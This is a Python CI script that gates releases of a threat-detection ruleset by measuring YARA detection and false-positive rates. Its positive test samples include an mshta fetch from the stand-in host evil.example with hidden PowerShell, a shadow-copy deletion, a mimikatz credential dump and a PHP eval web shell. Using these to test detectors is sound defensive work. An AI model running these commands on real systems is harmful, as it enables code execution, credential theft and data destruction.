#!/usr/bin/env python3
"""
Detection-rate and false-positive-rate quality gate for CDE-threat-rules CI.
Runs before commit/publish so regressions or false-positive spikes block the release.
"""

from __future__ import annotations

import json
import pathlib
import re
import sys


def extract_section(body: str, name: str, next_names: list[str]) -> str:
    m = re.search(rf"\b{name}\s*:", body, re.IGNORECASE)
    if not m:
        return ""
    start = m.end()
    end = len(body)
    for nxt in next_names:
        nm = re.search(rf"\b{nxt}\s*:", body[start:], re.IGNORECASE)
        if nm and start + nm.start() < end:
            end = start + nm.start()
    return body[start:end]


def parse_yara_rules(text: str) -> list[dict]:
    text = re.sub(r"/\*[\s\S]*?\*/", " ", text)
    text = re.sub(r"//[^\r\n]*", " ", text)
    rules = []
    for rm in re.finditer(r"rule\s+([A-Za-z_][A-Za-z0-9_]*)\s*\{([\s\S]*?)\n\}", text):
        name, body = rm.group(1), rm.group(2)
        str_sec = extract_section(body, "strings", ["condition"])
        cond_sec = extract_section(body, "condition", []).strip()
        if not str_sec or not cond_sec:
            continue
        strings: list[tuple[str, str, bool]] = []
        for sm in re.finditer(r'(\$[A-Za-z0-9_]+)\s*=\s*"((?:\\.|[^"\\])*)"([^\r\n]*)', str_sec):
            var_name = sm.group(1)
            raw = bytes(sm.group(2), "utf-8").decode("unicode_escape")
            nocase = "nocase" in sm.group(3).lower()
            strings.append((var_name, raw, nocase))
        if strings:
            rules.append({"name": name, "strings": strings, "condition": cond_sec})
    return rules


def eval_condition(cond: str, matched: dict[str, bool]) -> bool:
    c = cond.strip()
    if c.lower() == "all of them":
        return bool(matched) and all(matched.values())
    if c.lower() == "any of them":
        return any(matched.values())
    expr = re.sub(r"\$[A-Za-z0-9_]+", lambda m: "True" if matched.get(m.group(0), False) else "False", c)
    return bool(eval(expr, {"__builtins__": {}}, {}))


def scan_yara(rules: list[dict], payload: str) -> list[str]:
    low = payload.lower()
    hits = []
    for r in rules:
        m = {}
        for var_name, pat, nocase in r["strings"]:
            m[var_name] = (pat.lower() in low) if nocase else (pat in payload)
        if eval_condition(r["condition"], m):
            hits.append(r["name"])
    return hits


def main() -> int:
    repo_root = pathlib.Path(__file__).resolve().parent.parent

    rules_doc = json.loads((repo_root / "rules.json").read_text(encoding="utf-8-sig"))
    hashes = rules_doc.get("hashes", [])
    hash_set = {str(h.get("sha256", "")).strip().upper() for h in hashes}

    kg_path = repo_root / "config" / "known_good_blocklist.txt"
    kg_set = {
        line.strip().upper()
        for line in kg_path.read_text(encoding="utf-8").splitlines()
        if line.strip()
    } if kg_path.exists() else set()
    collisions = len(hash_set & kg_set)

    lol_doc = json.loads((repo_root / "loldrivers.json").read_text(encoding="utf-8-sig"))
    net_doc = json.loads((repo_root / "network_iocs.json").read_text(encoding="utf-8-sig"))
    lol_count = int(lol_doc.get("count", 0))

    yara_rules = parse_yara_rules((repo_root / "yara_core.yar").read_text(encoding="utf-8-sig"))

    # Construct EICAR in parts so local AV does not quarantine this test script
    eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    positives = [
        ("eicar", eicar),
        ("clickfix_mshta", "mshta.exe https://evil.example/a.hta && powershell -nop -w hidden"),
        ("shadowcopy_delete", "cmd /c vssadmin.exe delete shadows /all /quiet"),
        ("creddump", "privilege::debug sekurlsa::logonpasswords exit"),
        ("webshell", "<?php eval(base64_decode($_POST['x'])); ?>"),
    ]
    benigns = [
        ("benign_ps", "Get-ChildItem -Path C:\\Users | Select-Object Name, Length"),
        ("benign_md", "# Core Diagnostic Engine\n\nSystem diagnostics and repair toolkit."),
        ("benign_json", '{"rulesVersion": "1.4.3", "enabled": true}'),
        ("benign_bat", "@echo off\r\necho Running maintenance check...\r\nipconfig /flushdns\r\n"),
        ("benign_html", "<html><body><h1>Status Report</h1><p>All checks passed.</p></body></html>"),
    ]

    tp = sum(1 for _, txt in positives if scan_yara(yara_rules, txt))
    fp = sum(1 for _, txt in benigns if scan_yara(yara_rules, txt))
    det_rate = round(tp / len(positives), 4)
    fp_rate = round(fp / len(benigns), 4)

    passed = (
        len(hashes) > 0
        and collisions == 0
        and lol_count > 0
        and isinstance(net_doc, dict)
        and len(yara_rules) > 0
        and tp == len(positives)
        and fp == 0
    )

    report = {
        "passed": passed,
        "hashCount": len(hashes),
        "knownGoodCollisions": collisions,
        "lolDriverCount": lol_count,
        "yaraRuleCount": len(yara_rules),
        "detectionRate": det_rate,
        "falsePositiveRate": fp_rate,
    }
    (repo_root / "quality_report.json").write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8", newline="\n")
    print(json.dumps(report, indent=2))
    return 0 if passed else 1


if __name__ == "__main__":
    raise SystemExit(main())
